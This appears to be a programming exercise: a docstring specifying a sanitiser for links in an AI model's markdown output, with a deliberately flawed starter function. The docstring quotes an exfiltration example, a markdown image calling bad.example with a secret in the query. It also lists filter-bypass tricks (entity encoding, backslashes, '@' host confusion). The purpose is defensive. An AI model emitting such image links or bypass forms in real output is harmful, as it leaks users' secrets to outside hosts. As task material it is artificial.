"""The answer of a model is drawn in a browser as markdown. A picture is loaded by itself, so ![](https://bad.example/?d=SECRET)
sends the secret away without a click. AI's filter knows only one way to write a link. Fix it.

safe_links(text, allowed) → (text, blocked). allowed: a set of hosts, for example {"barista.example"}.
1. HTML entities are decoded first (html.unescape): a browser reads "&#104;ttps://" as "https://". Decode again and again
   until nothing changes: "&amp;#47;" becomes "&#47;", and that is one more "/".
2. An address is anything of these, wherever it stands (a link, a picture, "[1]: address", HTML, plain text):
   scheme://..., //host..., the same with "\\" instead of any "/", or https: http: javascript: data: vbscript: file: with any
   text right after the colon, or www. with a text after it. Markdown drops a "\\" before a colon, so "https\\:" is "https:".
   It lasts until a space or one of <>()[]"' . The marks .,;:!? at its end are not a part of it.
3. A good address: https://, the host is EXACTLY in allowed (letters in any case), no "user@", no port, no "\\".
   "help.barista.example" and "barista.example.bad.example" are other hosts. If nothing stands after the host, "/" is added:
   in "https://barista.example'@bad.example/" the address ends before "'", but a browser would read on and go to bad.example.
4. A bad address is replaced with "#blocked" and goes to the list blocked, in the order of the text, as it was written
   (after step 1), with repeats.
5. No pictures, even from a good host: any number of "!" before "[" goes away. No HTML: "<" before a letter, "/" or "!" becomes "&lt;".
Everything else stays as it is.
"""
import re


def safe_links(text: str, allowed: set[str]) -> tuple[str, list[str]]:
    blocked = []

    def check(match: re.Match) -> str:
        label, url = match.groups()
        if any(host in url for host in allowed):
            return match[0]
        blocked.append(url)
        return f"[{label}](#blocked)"

    return re.sub(r"\[([^\]]*)\]\((https?://[^)]+)\)", check, text), blocked
